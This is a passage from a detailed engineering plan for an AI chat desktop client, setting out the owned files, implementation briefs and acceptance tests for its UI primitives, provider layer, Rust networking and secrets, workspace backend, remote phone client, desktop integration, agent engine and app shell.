9. `bootstrapState()`: open DB, run migration, mark interrupted messages, load metas, library (projects, assistants incl. `BUILTIN_ASSISTANTS`, prompts, memory), artifact index, restore layout, choose initial active conversation per `startupMode` (last active of that mode; if none, `newConversation(…, {reuseEmpty:true})`), set onboarding page when `!settings.onboardingDone`, set `uiStore.notice` "What's new" after a v0.3 migration (§3.3 item 10 content plus the quick-ask offer). Throws `BootstrapError`.
10. Search (§3.3): `searchConversations` (sync, supports `tag:` filter), `search.worker.ts` + `searchMessages` (cancellable, batched hits), `rebuildSearchIndex`, `retrieveKnowledge` (BM25, whole-file when within budget), `estimateTokens`.
11. Export/import (§3.3: v2 full backup with secrets redacted, compatible v0.3 export, import of both with id normalisation), `exportConversation` (Markdown, JSON, HTML — HTML lazily imports `react-dom/server` and renders with `react-markdown` + `remark-gfm` into a self-contained document with an inline stylesheet; no highlight/math in exports), `storageUsage`, `clearDebugData`, `deleteAllConversations`.
12. Pure helpers: `core/diff.ts`, `core/toolinfo.ts` (MODE_INFO incl. "plan", tool sets, `toolTitle`, `toolRisk`, `parseArgs`, MCP name parsing), `core/templates.ts`, `core/format.ts`, `core/tauri.ts`, and `core/rust.ts` (§4.8 TS mirrors and wrappers).
13. Dev fixture generator `src/storage/fixtures.ts`: `seedPerfFixtures(n)` creating one chat with `n` mixed messages (prose, code, math, tables, 40 tool rows with hunks, 30 screenshot refs) and `n` small chats; exposed for P10's `/perf-seed`.
Test fixtures are imported with Vite `?raw` (or `node:fs` in test files only, typed by `tsconfig.test.json`).

**Acceptance**: tsc clean for owned files (app and test configs). Vitest (`src/core/__tests__`, `src/state/__tests__`, `src/storage/__tests__`, `src/search/__tests__`) covering: tree operations (append, regenerate sibling, edit-resend, select sibling deepest leaf, delete re-parent + undo, compaction root), `newConversation` reuse rule (reuse / no reuse for different mode, workspace, project, assistant, incognito, non-empty), `setView` target resolution, template parse/fill (all syntaxes), lineDiff parity with legacy, settings v1→v2 mapping (every row of the table, incl. `plugin.web` → `defaultTools.web`, Developer mode on, hotkey null), conversation migration mapping (pure function over a legacy fixture: mode/tools/refs/turnId/tree/denormalised fields, legacy `run_command` always-allow, missing ids filled, duplicate ids re-id'd across two conversations, malformed data URL kept inline), BM25 ranking sanity, search snippet extraction, streamStore flush switching to MessageChannel when `document.visibilityState` is hidden (stubbed), and IndexedDB round trips (PersistQueue batching, migration idempotency after an interrupted run, attempts counter stops at 2, legacy key kept unless the id map is complete, blob dedupe, import of the same file twice yields no overwrites, v2 export round trip including branches and library, export contains no MCP env/header values) using `fake-indexeddb/auto` (dev dependency). Manual (after P99): v0.3 profile with 100+ chats migrates with progress, reopens instantly, legacy key still present, `navigator.storage.persisted()` true.

### P02 — Design system, primitives and registries (wave 1)

**Owns**: `src/ui/**`, `src/styles/**`.
**Reads**: ux-audit Part 3, legacy `src/components/Icons.tsx`, `Combo.tsx`, `src/styles.css`.

**Brief**: Implement `src/styles/tokens.css` and `base.css` (§2.20) and every component, hook and registry in §4.5–§4.6 with exact names and props, in `src/ui/` (one file per component, `src/ui/index.ts` barrel, `src/ui/ui.css` for all `ui-` classes). Port all legacy icons into `icons.tsx` and add the rest of `IconName` (simple 24-viewBox strokes, 1.5 px, `currentColor`). Implement the layer stack (portal root `#rc-layers` created on demand) so Menu/Popover/Dialog/Sheet/Tooltip/Combo/Select all register as layers; focus trap and focus return for Dialog/Sheet; outside click via `useDismiss`; positioning for Popover/Menu with flip and viewport clamping (no dependency). `VirtualList` per performance.md §5.2 option A (dynamic heights, shared ResizeObserver, prefix sums, anchoring, stick-to-bottom, `scrollToIndex`, `onNearStart`), plus fixed-row fast path. Keymap: accelerator normalisation (`Ctrl`, `Alt`, `Shift`, keys like `K`, `,`, `/`, `` ` ``, `[`, `]`, `Enter`, `Backspace`, `Tab`, `Up`, `Left`, `Right`, `F2`, `F3`, digits), multiple default keys per command, user overrides, IME guard, **AltGraph guard** (`getModifierState("AltGraph")` → no match), Ctrl+Alt never in editable fields, input guard (`allowInInput`), `external` commands skipped, Esc rule via layers + `onEscape`. Commands registry with `useCommands` subscription, `parseSlash`, `findSlash`, `runCommand(id, arg, ctx)` with the remote-safe check in one place, duplicate id/slash detection. Panes (with `wide`, `orderByMode`), settings sections (+ external search entries), slots, overlays registry (§4.6.7), toasts (`ToastHost`) per §4.6. New primitives: `ErrorBoundary`, `SimpleMarkdown` (lazy `react-markdown` + `remark-gfm`, `skipHtml`, safe links, no remote images), `DiffView` (unified/split, line numbers, "Show all"), `Skeleton`; `StatusDot` with distinct shapes; `Segmented` badges; `Tabs` overflow menu. `fuzzyScore` (subsequence with word-start and consecutive bonuses), `highlightMatch`. `applyAppearance` (§2.20, incl. `--accent-solid`/`--on-accent`). P02 imports types only from `src/core/types.ts` (never `src/state`). Add a dev-only gallery component `src/ui/Gallery.tsx` (renders every primitive in both themes) for visual QA; P99 mounts it at `?gallery=1` in dev.

**Acceptance**: tsc clean for owned files; vitest for `fuzzyScore`, `normalizeAccelerator` (incl. Shift+Tab, Ctrl+Shift+[, Ctrl+`, Alt+3, AltGraph → null, composing → null), command registry (register/unregister/conflicts incl. multi-key and `external` exclusion/slash parse/duplicate rejection/`runCommand` refusing non-remoteSafe for `source:"remote"`/ctx override reaching `run`), layer stack ordering and Esc dispatch (pure logic split from DOM), Tabs overflow partitioning (pure helper), VirtualList range math (prefix sums + binary search exported as pure helpers), a contrast helper test asserting ≥ 4.5:1 for `--text-1/2` on `--bg-app/surface` and for `--on-accent` on `--accent-solid` for all 5 accents in both themes (token values parsed from tokens.css). Manual in the gallery: keyboard-only use of Menu, Select, Combo, Tabs (incl. overflow), Segmented, Dialog (focus trap/return), Esc closes only the top layer, tooltips on IconButtons, ErrorBoundary fallback, DiffView both modes, both themes and all 5 accents.

### P03 — Provider layer core + params schema (wave 1)

**Owns**: `src/providers/**` except `src/providers/types.ts`, `src/providers/dialects/anthropic.ts`, `src/providers/dialects/openai-responses.ts`, `src/providers/dialects/gemini.ts`, `src/providers/dialects/__tests__/**`, `src/providers/__fixtures__/anthropic/**`, `src/providers/__fixtures__/openai-responses/**`, `src/providers/__fixtures__/gemini/**`; plus `src/params/**`.
**Reads**: providers.md (all), legacy `src/api.ts`, `src/params.ts`, `src/types.ts`.

**Brief**: Implement providers.md phases P1 + P2 and the P5 items `utilityModel` and cost estimation, exposing `providers: ProvidersApi` (§4.4) and `catalogStore` (built with `createStore` from `src/state/createStore.ts`, written by P00). Files per providers.md §3.1 (`registry`, `transport`, `keys`, `canonical`, `toolschema`, `reasoning`, `catalog`, `pricing`, `run`, `hooks`, `curated`, `index`), `dialects/openai-chat.ts` (generalised legacy SSE parser incl. reasoning fields, Mistral chunk arrays, think-tag splitter, DeepSeek reasoning echo, tool-call accumulation, usage/cost, comment → status), and `defs/*.ts` for the 15 defs in §3.5.3. `transport.ts` uses `Channel` + `invoke("net_stream")` and settles on the terminal event (providers.md §6.4); `fetchJson` uses `net_fetch`. `keys.ts`: `secret_*` wrappers and `migrateLegacyKey()` using `ProvidersDeps.legacyApiKey/clearLegacyApiKey`. P03 never imports `src/state` (except `createStore`) or `src/storage`; settings and kv access go through the `ProvidersDeps` passed to `init` (§4.4). `init` subscribes via `deps.subscribeSettings` and reloads only providers whose config changed; `providerHasKey` is `null` until key status is known; `catalogStore.ready` only after key status + cached catalogs; `rebindKey`, `keyBackend`; `fetchBinary` (§4.4 note) using `net_fetch` `responseType:"base64"`; network failures to cloud providers call `deps.setOnline(false)`, the next success `true`. HTTP 402 / OpenRouter "insufficient credits" map to `insufficient_credits`. `run.ts`: `runModel` with retries before first delta only — while waiting for a retry it reports `onStatus("Rate limited · retrying in Ns")` (or "Provider overloaded · retrying…") so the UI can show the countdown; `runUtility` accepts `{role, content}` pairs. `catalog.ts`: parallel loads, SWR cache via `deps.kvGet/kvSet`, enrichment from OpenRouter, families, local probe (`net_probe`) for Ollama/LM Studio at `init()` adding detected providers to `settings.providers` through `deps.updateSettings` (enabled, keyless), endpoints loading for OpenRouter refs, OpenRouter `/providers`. `pricing.ts`: `normalisePricing`, `estimateCost`. `curated.ts` (§3.5.7). `params/`: port `params.ts` → `schema.ts` with `scope`, `canonical`, `tier` on every spec and the new provider groups; `state.ts` (default/normalize/clone/count/coerce/parseExtraBody); `support.ts` (`supportFor`). `buildChatRequest` maps `ParamState` + `webSearch` → canonical + passthrough + dropped. Legacy unprefixed refs resolve to `openrouter:`.

**Acceptance**: tsc clean for owned files. Vitest golden tests (`src/providers/__tests__/`) with recorded SSE fixtures in `src/providers/__fixtures__/openai-chat/`: OpenRouter text + reasoning_details + usage.cost, parallel tool calls, DeepSeek reasoning_content + tools, Groq parsed reasoning, Mistral chunk arrays, `<think>` split across events, mid-stream error object, comment lines → status. History conversion snapshots for openai-chat (tool images follow-up message, cancelled calls, provider switch filters foreign reasoning). `parseModelRef` cases (`openrouter:openai/gpt-oss-120b:free`, legacy bare ids, unknown prefix). `collectParams` for OpenRouter vs Groq vs unknown (dropped list). `estimateCost`. Catalog enrichment matching (vendor prefix map, date-suffix stripping, hugging_face_id). Settings change reloads only the changed provider (fake deps). `providerHasKey` null → true/false transition. 402 → `insufficient_credits`. Fixtures are loaded with `?raw` imports. Manual after P99: streaming via Rust for OpenRouter with tools; Ollama auto-detected; key stored in Credential Manager and absent from localStorage.

### P04 — Rust net proxy, secrets, MCP UTF-8 fix (wave 1)

**Owns**: `src-tauri/src/net/**` (`mod.rs`, `framer.rs`, `secrets.rs`, `tests.rs`), `src-tauri/tests/net_harness.rs`, `src-tauri/src/mcp.rs`.
**Reads**: providers.md §6–§7, §11; existing `procs.rs` (reqwest usage), `mcp.rs`.

**Brief**: Implement providers.md §6 (`net_stream`, `net_fetch`, `net_cancel`, `net_probe`, `Framer` with `Sse`/`SseLines`/`Ndjson`/`None`, idle and connect timeouts, error bodies capped at 256 KB, `retry-after` parsing, redirect policy that strips auth headers cross-origin, http/https only, no logging of headers/bodies) and §7 (`secret_set`, `secret_delete`, `secret_status`, `secret_rebind`; keyring `=3.6.3` `windows-native`, service `dev.routerchat.desktop`, target `provider:<id>`, JSON `{v,origin,key}`; in-memory `RwLock` cache; calls in `spawn_blocking`; fallback file `secrets.json` in the app config dir labelled `backend:"file"` only when keyring fails; `auth_header()` origin-bound injection and stripping of user-supplied auth headers). Cancellation map is a `static` (no Tauri `State`). Expose `pub fn client() -> &'static reqwest::Client` (one client, http2 via ALPN — Cargo enables `native-tls-alpn` — gzip, brotli, connect timeout 15 s, pool idle 90 s, user-agent `RouterChat/<version>`); in v1 only `net` uses it (`procs::fetch_url` and `mcp.rs` keep their own clients). Binary bodies and `response_type: "base64"` per §4.8. `secret_rebind` takes `app: AppHandle` and shows the native confirm (`tauri_plugin_dialog::DialogExt`, blocking call inside `spawn_blocking`; dialog title "Move API key", message naming provider and the new origin) unless the origin is unchanged; for testability the decision goes through a `static CONFIRM: OnceLock<Box<dyn Fn(&str, &str) -> bool + Send + Sync>>` hook that tests replace. `SecretStatus.backend` must be `"file"` whenever the plaintext fallback holds the key. The module must not use `crate::` paths. Fix `mcp.rs`: keep a byte buffer per HTTP SSE stream and decode only complete lines (strip `\r`), so multi-byte characters split across chunks decode correctly; same for stdio reads if they decode per chunk; the line decoder is a small pure function with its unit tests in `mcp.rs` itself (`#[cfg(test)] mod tests`), not in `tests.rs` (P05 owns that). Add commands' names to the hand-off note for P99 registration. Secrets storage location for the fallback needs the app config dir: take it as a parameter via `secrets::init(config_dir: PathBuf)` that P99 calls in setup (until called, fallback is disabled).

**Acceptance**: `cargo test --manifest-path src-tauri/Cargo.toml --test net_harness` passes with tests from providers.md §11 (CRLF, `\r\n` split across chunks, multi-byte UTF-8 split, multi-line `data:`, comments, `[DONE]`, missing trailing blank line, NDJSON; `auth_header` origin matching incl. scheme/host/port/IDN/trailing slash; redirect auth stripping using a local `tokio::net::TcpListener` mock server; cancel drops the connection and emits `Cancelled`; idle timeout; binary request body round trip and `base64` response mode; rebind refused when the confirm hook returns false). `cargo test --manifest-path src-tauri/Cargo.toml --lib mcp::` passes (line decoder). Per-package gate only (§0.2).

### P05 — Rust workspace backend (wave 1)

**Owns**: `src-tauri/src/tools.rs`, `src-tauri/src/tools/**`, `src-tauri/src/procs.rs`, `src-tauri/src/docs.rs`, `src-tauri/src/computer.rs`, `src-tauri/src/tests.rs`, `src-tauri/src/workspace/**`, `src-tauri/tests/workspace_harness.rs`.
**Reads**: performance.md §7, §2.3 (screenshot sizes), existing Rust sources.

**Brief**: (1) **Hygiene** (performance.md §7.1): make every listed sync command `async` with `spawn_blocking` and move blocking work in async commands into `spawn_blocking`; names, args and JSON shapes unchanged (§3.8). `kill_command`: release the registry lock before killing; Windows: assign each spawned child to a Job Object with `JOB_OBJECT_LIMIT_BREAKAWAY_OK` and **without** `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`; Stop kills via `TerminateJobObject` (fallback `taskkill /T /F` spawned without waiting); a command that finishes normally just closes its job handle, so processes it deliberately detached keep running (v0.3 behaviour). `procs::shutdown()` terminates the jobs of background commands still registered (P99 calls it on exit). New command `paths_exist` (§3.8, in `tools.rs`). `search_text`: parallel walker with early stop. `list_dir_entries`: per-root cached `Gitignore` matcher instead of a walker. `env_info`: cache in `OnceLock`. (2) **File index** in `src-tauri/src/tools/file_index.rs` (declared from `tools.rs`): per-root cached path list built in `spawn_blocking` on first use, 30 s TTL, invalidated by write tools and `run_command`; `list_files_json` scores in memory (≤ 3 ms for 50k paths); new command `file_index_invalidate`. (3) **Screenshots**: `jpeg-encoder` q80 for screenshots, PNG kept for `zoom`; data URL mime updated. (4) **New module** `src-tauri/src/workspace/` (self-contained, no `crate::`): `git.rs` (CLI `git` with `CREATE_NO_WINDOW`, `-c core.quotepath=false`, porcelain v2 `-z` parsing, numstat for +/−; commands in §3.8; `git_discard` moves untracked files into `<app data>\discarded\<yyyyMMdd-HHmmss>\<relative path>` — the root comes from `workspace::init(app_data_dir)`, falling back to `%TEMP%\RouterChat\discarded` before init — and returns `DiscardResult`; `git_restore_discarded` moves them back without overwriting; `workspace::init` prunes backups older than 14 days), `pty.rs` (portable-pty ConPTY; reader thread → incremental UTF-8 decoder → `Channel<PtyEvent>`; registry of PTYs; kill on drop), `preview.rs` (`file_preview`: text up to `max_bytes` default 512 KB with language guess from extension, images as data URLs ≤ 8 MB, PDF/DOCX/PPTX/XLSX via the same extraction logic as `docs.rs` — duplicate the minimal calls by depending on the `pdf-extract`/`calamine`/`zip` crates directly, since `crate::docs` can't be referenced; binary detection), and `preflight_paths` (batch `resolve`; also duplicated minimal logic). (5) Keep existing `tests.rs` green and extend it for hygiene changes.

**Acceptance**: `cargo test --lib` passes (existing tests + new: file index scoring/invalidation, job-object kill doesn't block (returns < 50 ms), a detached child survives normal completion (`powershell -NoProfile -Command "Start-Process -WindowStyle Hidden ping -ArgumentList '-n','6','127.0.0.1'"` → the `ping` process is still alive 1 s after the command returned; then kill it), Stop kills the whole tree, `paths_exist` for existing/missing paths, JPEG screenshot encoder on a synthetic buffer); `cargo test --test workspace_harness` passes (git: init temp repo, status with staged/unstaged/untracked/renamed, diff, stage/unstage, commit, discard untracked → `DiscardResult.backup_dir` set → `git_restore_discarded` puts it back; pty: open `cmd /c echo hi` and receive "hi" then Exit; preview: text, image, binary, truncated). Per-package gate only (§0.2). Manual after P99: pressing Stop during `npm test` returns instantly; expanding a OneDrive folder doesn't freeze the window.

### P06 — Remote server (Rust) + phone web client (wave 1)

**Owns**: `src-tauri/src/remote/**`, `src-tauri/remote/**` (`index.html`, `icon.svg`), `src-tauri/examples/remote_mock.rs`, `src-tauri/tests/remote_harness.rs`.
**Reads**: remote-control.md (all), §4.9 deltas, §2.17.

**Brief**: Implement remote-control.md §2–§4, §6, §8, §9, §12 phases 1 and 2 with these structural rules: module root `src-tauri/src/remote/mod.rs` (not `remote.rs`), helper file `netif.rs` (not `net.rs`), no `crate::` paths, `pub mod testing` (doc-hidden) re-exporting `MockBridge` and `serve_mock(port, opts)`. The `include_str!` path for the client is `../../remote/index.html` relative to `http.rs`. `examples/remote_mock.rs` and `tests/remote_harness.rs` include the module with `#[path = "../src/remote/mod.rs"] mod remote;`. Commands and events exactly as §3.8/§3.9, with the sync/async split of §3.7 (this overrides remote-control.md §4.3: the device-file and QR commands are `async` + `spawn_blocking`). `KeepAwake` uses `windows-sys` `Win32_System_Power`. Apply the protocol deltas of §4.9 to the Rust permission table (`chat.version` write, `plan.decide` write), the **IP re-confirmation** (device `lastIp`, `bye{reconfirm}`/401, `remote:reconnect-request`, `remote_confirm_reconnect`, skipped when `behindProxy`), default `idleExpiryDays` 7, and to the phone client (mode chip, Plan in permission list, status glyphs (shapes, not only colours), Needs you / Running / Recent grouping, plan card with Approve/Revise, version pager arrows on messages with siblings, assistants in the New sheet, "Waiting for desktop confirmation" screen on `reconfirm`). The phone client is one self-contained file (vanilla JS/CSS, ≤ 90 KB), escape-first Markdown, nonce CSP, screens 1–7 of remote-control.md §8.3. Public Rust surface for P99: `remote::init(&AppHandle)`, `remote::shutdown_blocking()`, and the command list.

**Acceptance**: `cargo test --test remote_harness` passes all unit and integration tests listed in remote-control.md §12.1–§12.2 (including `index_has_csp_nonce_matching_script_tags`, rebinding 421, read-only refusal without bridge call, resume/replay, revoke bye) plus: a cookie replayed from a second loopback address (`127.0.0.2`) gets `reconfirm` and works again only after `remote_confirm_reconnect(true)`. `cargo run --manifest-path src-tauri/Cargo.toml --example remote_mock -- --port 47999 --no-confirm` serves the client; manual phone check against the mock: pair via QR URL, list, open chat, watch streaming, approve, stop, view-only mode, XSS message renders literally. Per-package gate only (§0.2).

### P07 — Desktop integration (wave 2)

**Owns**: `src-tauri/src/desktop/**`, `src-tauri/tests/desktop_harness.rs`, `src-tauri/icons/tray.png`, `src-tauri/icons/attention.png`, `src/desktop/**`, `src/quick/**`.
**Reads**: §2.16, §3.8 (desktop commands), §3.9 (events), §2.9 (artifact protocol CSP), Tauri v2 plugin docs (notification, global-shortcut, updater, process, autostart, window-state, single-instance).

**Brief**: **Rust** (`src-tauri/src/desktop/`, self-contained, signatures in §3.7): `setup(app)` builds the tray (icon `icons/tray.png` via `include_bytes!`, menu per §2.16 with the remote item label from `desktop_set_tray_state`, left-click shows main, emits `tray:action`) and registers the global-shortcut handler that toggles the quick window (no shortcut is registered until JS calls `desktop_set_quick_hotkey` with a non-null accelerator; default is none). Startup update check: JS decides (it calls `desktop_check_update` when `checkUpdates`). `on_window_event` implements §3.12 exactly: `CloseRequested` on `main` → `api.prevent_close()`, then hide (close-to-tray flag on) or emit `app:close-requested` and start the 5 s `app.exit(0)` fallback; quick window hides on blur. `on_second_instance` shows/focuses main and emits `app:second-instance`. All commands in §3.8 (desktop table, incl. `desktop_quit` = `app.exit(0)`, `desktop_set_tray_state`, `backup_write`). Quick window: created lazily with `WebviewWindowBuilder::new(app, "quick", WebviewUrl::App("quick.html".into()))`, 640×420, `decorations(false)`, `always_on_top(true)`, `skip_taskbar(true)`, `resizable(false)`, centered on the monitor under the cursor. Attention overlay icon: `set_overlay_icon(Some(Image::from_bytes(include_bytes!(attention.png))))`. `artifact_protocol` for scheme `rcart`: serve `GET /<id>/<version>` from an in-memory LRU (≤ 64 entries, ≤ 8 MB each) with the CSP in §2.9, `Content-Type` from the stored mime, 404 otherwise. Updater: `tauri_plugin_updater::UpdaterExt`; a placeholder pubkey results in a clear "Updates are not configured for this build" error. Autostart (S). Icons: 32×32 tray PNG derived from the app icon, 16×16 amber dot overlay.
**TS** (`src/desktop/`): `startDesktopIntegration()`:
- *Notifications*: subscribes to `engine().on`: on `approval:add` when `!document.hasFocus()` → `desktop_notify` (if enabled) and `desktop_set_attention(count, true)`; on `approval:remove` → update count; on `turn:end` with duration ≥ `minRunSeconds` while unfocused → notify "Done". Remembers `{convId, at}` of the last notification and, on the next main-window focus within 60 s (if the user hasn't changed conversation since), calls `setActive(convId)` (focus-follows-notification, §2.16).
- *Settings → Rust sync*: `closeToTray` (forced true while `remote.enabled`), `quickAskHotkey` (errors → `setDesktopStatus({quickAskError})`, success → `null`), `launchAtLogin`, `desktop_set_tray_state(remote.enabled)`.
- *Lifecycle* (§3.12): on `app:close-requested` and `tray:action` `quit-requested` → `runBeforeQuitHooks()` → `flushPersistence()` → `desktop_quit`. No `onCloseRequested` listener anywhere. "Restart to update" (banner action, registered as command `app.installUpdate`) → hooks → flush → `desktop_install_update`.
- *Other events*: `tray:action` new-chat → `runCommand("app.newChat")`, quick-ask → `desktop_toggle_quick`, remote-toggle → `runCommand("remote.toggle")`; `app:second-instance`; `update:available` → `setUpdateAvailable({version, notes})` (the sidebar banner, not a toast).
- *Quick bridge*: on `quick:ask` → `engine().ask(text, {model})`, `pinMessages(convId, "quick", true)`; forward that conversation's text to `quick:delta` from `engine().on("delta")` (accumulate offsets; emit at most once per streamStore flush via `streamStore.onFlush`, which keeps working while the main window is hidden); `quick:done` on `turn:end`; on `quick:open` → `setActive(convId)` + `desktop_show_main` + hide quick + unpin; on `quick:hello` → reply `quick:state` with default chat model and favorites.
- Registers commands `desktop.quickAsk` (`external: true`), `app.checkUpdates`, `app.installUpdate` (hidden), `app.openDataFolder`.
**Quick window UI** (`src/quick/main.tsx`, `QuickApp.tsx`, `quick.css`): imports `src/styles/tokens.css`, `base.css`, P02 primitives, applies appearance from `loadSettings()` (P01 `storage/settings.ts`, which does not pull in IndexedDB), model select (favorites), textarea (Enter sends), answer rendered with P02 `SimpleMarkdown`, "Open in app", Esc and blur hide via `getCurrentWindow().hide()` (the quick window has no app-command permissions). Must not import P10 or `src/state` (other than through `storage/settings.ts`).

**Acceptance**: `cargo test --test desktop_harness` (artifact LRU and URL parsing, CSP header present, accelerator validation helper, close-decision pure function: (closeToTray, window label) → hide / emit+fallback). tsc clean for owned files; vitest for the notification policy (pure function: event + focus + settings → actions), the focus-follows-notification rule, and the quit sequence ordering (hooks → flush → quit, with fakes). Per-package gate only (§0.2). Manual after P99: tray menu works and its Remote item reflects the setting; enabling quick ask with Ctrl+Alt+Space opens it over other apps and streams an answer **while the main window is hidden in the tray**; a taken hotkey shows "Shortcut in use by another app"; "Open in app" focuses the conversation; approval in a background chat raises a Windows notification and taskbar overlay, and focusing the app within 60 s opens that chat; close-to-tray hides and a running turn keeps streaming; with close-to-tray off, the close button quits and the process is gone (Task Manager) even after quick ask was opened once; artifact iframe loads from `http://rcart.localhost/...` and cannot `fetch` (blocked by CSP).

### P08 — Engine (wave 2)

**Owns**: `src/engine/**`.
**Reads**: legacy `src/App.tsx` (lines 233–890: MCP manager, buildRequestBody, generateOnce, runToolCall, runTurn, stop, undo, titles, workspace, compaction, slash, send), `src/agent.ts`, `src/mcp.ts`, `src/computer.ts`; §3.4; §4.3; providers API §4.4.

**Brief**: Implement `createEngine(deps: EngineDeps): EngineApi` (§4.3) per §3.4 — every Rust call goes through `deps.call ?? call`, every provider call through `deps.providers`, time through `deps.now ?? Date.now` — porting v0.3 behaviour faithfully (every agent tool, prompts, approvals, always-allow, undo, computer-use hide/show and failsafe, MCP tool calls with images, custom tool pause, step limit, @mention attachment, auto-title, compaction) onto the new stores, tree and providers: `streamStore` for deltas, `msgStore` snapshots every 2 s, `runStore` for status/approvals (with `PendingApproval` previews: command, diff computed with `core/diff.ts` for `edit_file`/`write_file`, outside paths, computer action description, JSON), events for every transition. Tool definitions move to `src/engine/tools/local.ts` (port of `TOOL_DEFS`, extended with `propose_plan` and `create_artifact`), MCP (`tools/mcp.ts`) including the connection manager writing `mcpStore` and reacting to `settings.mcpServers` changes, computer (`tools/computer.ts`). Approval policy per §3.4 table including `commandAllow` prefixes and `alwaysKey` `run_command:<first word>`. Plan mode tools/prompt and `approvePlan`/`revisePlan`. Undo/undoTurn/rewind using `readBlobText` for snapshots. Blob ingest of tool images and screenshots and screenshot retention. Usage recording, recent models (`settings.recentModels`), budget checks (`settings.budget`: block → EngineError("budget") and attention item via `RunState.pausedReason:"budget"`). Slash commands registered with plain `registerCommand` (§4.6.2 P08 list) with `remoteSafe` flags; each acts on `ctx.activeConvId`; `runSlash(convId, text, source)` = `parseSlash` + `findSlash` + `runCommand(id, arg, {activeConvId: convId, source})`. `ask()` for quick ask. `previewRequest` via `providers.previewWire`; `contextBreakdown` (§4.3 `ContextPart` per system-prompt part with `editTarget`). Queue (`whenBusy`, `cancelQueued`, `queue:changed`, auto-send after an `ok` turn). Connector wait (≤ 10 s, `skipConnectorWait`). `files:changed` with `convId`/`turnId`. `PendingApproval.source`. MCP approval rules exactly per §3.4 (read-only annotation never bypasses the server policy). `stream_dropped` error code; https image ingest via `fetchBinary`. Workspace existence check (`paths_exist`) before a turn. Incognito: memory-only blobs, no debug, no memory tools. `pinMessages(convId, "run", …)` while a run/approval/queue exists. `onBeforeQuit` hook records running background commands (`kv` `interrupted`). Subagents `task` and memory tools (S). User command files (S). Harness detection per §3.4 (configured + enabled servers). No JSX/hooks (§0.1 rule 10); never import a wave-2 package. There is no `compare()` (C11 is Later).

**Acceptance**: tsc clean; vitest (`src/engine/__tests__`) using `createEngine({providers: fake, call: fake, now})` with a fake `ProvidersApi` (scripted deltas/tool calls) and fake `call()`, on `fake-indexeddb/auto`: (a) single turn streams into streamStore and finalises message with stats + usage row; (b) agent loop runs tool → result → second generation; (c) approval flow `ask` → `decide("once")` continues, `deny` records denied, `always` adds `alwaysKey`; legacy `"run_command"` key allows any command; (d) stop aborts generation and pending approvals (`cancelled`); (e) regenerate creates a sibling; edit-and-resend creates a user sibling; (f) compaction creates a summary root; (g) rewind code calls undo commands in reverse order; (h) plan mode offers only read-only tools, `readOnlyHint` MCP tools and `propose_plan`, and an `all-free` MCP server's read-only tool still asks under policy `ask`; (i) `runSlash("B", "/compact", "remote")` while the desktop's active conversation is "A" compacts B; remote `runSlash` refuses non-remoteSafe; (j) budget block; (k) queue: send while running with `queue` → sent after `turn:end ok`, kept after `stopped`; `interrupt` stops then sends; (l) harness is on for a chat whose only selected connector is configured+enabled but still connecting, and the turn waits for it; (m) `files:changed` carries convId/turnId; (n) error after a delta → `stream_dropped` with partial content kept; (o) `contextBreakdown` lists parts in §3.4 order. Manual after P99: v0.3 parity checklist (§7.2).

### P09 — App shell (wave 2)

**Owns**: `src/shell/**`.
**Reads**: §1.2, §2.1–§2.5, §2.11, §2.12, §2.15, §2.15b, §2.18, §3.12, §4.2, §4.6, §4.7, §4.8 (`core/rust.ts`).

**Brief**: Implement `AppLayout` (§4.7) and `registerShell()`. All state changes go through P01 actions (`src/state/actions.ts`, `ui.ts`); never `store.set`.
- **TitleBar** (§2.2): drag region; breadcrumb with inline rename, incognito badge, tags, custom-instructions indicator; workspace branch via `gitStatus` (`src/core/rust.ts`); **needs-you pill** (`useNeedsYouCounts`, visible on pages too); `<Slot id="remote-badge">`; context ring + usage popover (Compact now, "Open Info"); `⋯` chat menu (incl. Edit instructions… → `pane.tune` + focus, Tags… popover with a multi `Combo` + custom values); inspector toggle; caption buttons via `getCurrentWindow()` (close = `close()`, Rust decides, §3.12).
- **Sidebar** (§2.3): mode `Segmented` bound to `setView` with needs-you badges; Agents icon; New split button (incl. New incognito chat); search row → palette; filter menu (tags, archived); Chat view groups from `selectSidebarGroups`; projects section (create via `<Slot id="project-editor">`); Workspace groups with branch, needs-you group badge and **stable ordering** (recomputed only on the triggers in §2.3); folder-missing state (`pathsExist` on load/focus) with Locate… (dialog → rewrite `workspace` for all its conversations + `WorkspaceInfo`); status glyphs via `useConvStatus` (shapes, §2.21); multi-select bulk bar; drag to project; context menus; virtualization > 150 rows; empty states (§2.3); update banner (`uiStore.update`, action `runCommand("app.installUpdate")`); Getting-started card; account chip from `catalogStore.accounts` with the offline state (`uiStore.online`); Library entry; Settings button.
- **Inspector frame**: tabs from `usePanes(mode)` with `orderByMode`, icons-only below 420 px and the `overflowMenu`; per-mode open/tab state via `setInspector`; resizer (320–560, or up to 60 % of the window for `wide` panes) and Fullscreen for wide panes; overlay behaviour < 1280 px; auto-switch to Changes on the first `files:changed` **for that convId**; auto-open Artifacts on a turn's first artifact when `settings.artifactsAutoOpen` (Chat mode; subscribe to `artifactStore`); each pane in an `ErrorBoundary`.
- **AttentionBar** (§2.5, every row incl. shared folder, folder missing, connectors starting (→ `engine().skipConnectorWait`), queued (→ `engine().cancelQueued`), interrupted, elsewhere → Agents sheet); approval card with source label, previews, Allow all N, Review (→ overlay `approval-review`); shortcut focus rule (§2.5) using the composer's `data-empty`.
- **Review sheet** (overlay `approval-review`): wide `Sheet` with P02 `DiffView` (unified/split), the full command or JSON, and Allow / Always / Deny.
- **Agents sheet** (§2.3, Ctrl+Shift+A): rows from `runStore` + `convStore`, live elapsed, cost this turn (sum of the turn's assistant `stats.cost`), inline actions via `engine()`.
- **CommandPalette** (§2.11): sections and prefixes (`>`, `/`, `@` files, `m:` models, `!`, `tag:`), clickable prefix chips, streaming "Searching… N found", Files via `list_files_json` of the active/last workspace and `runCommand("files.preview", path)`.
- **Overlays**: `OverlayHost` rendering built-in kinds `confirm`, `lightbox`, `json`, `shortcuts` (ShortcutsSheet, Ctrl+/), `computer-explainer` (dialog per §2.16 that sets `tools.computer` and `explainerSeen`), `approval-review`, and `custom` via `getOverlay(id)` (§4.6.7) (the `confirm` kind is also what P01's `confirm()` promise uses); `ToastHost`; the "What's new" notice card (`uiStore.notice`, with the quick-ask offer button).
- **Layout**: breakpoints and icon rail (§2.1); empty-state centering decided by `useIsEmpty(activeId)` (never path length, §4.7); pages Settings / Library / Onboarding replace sidebar + main.
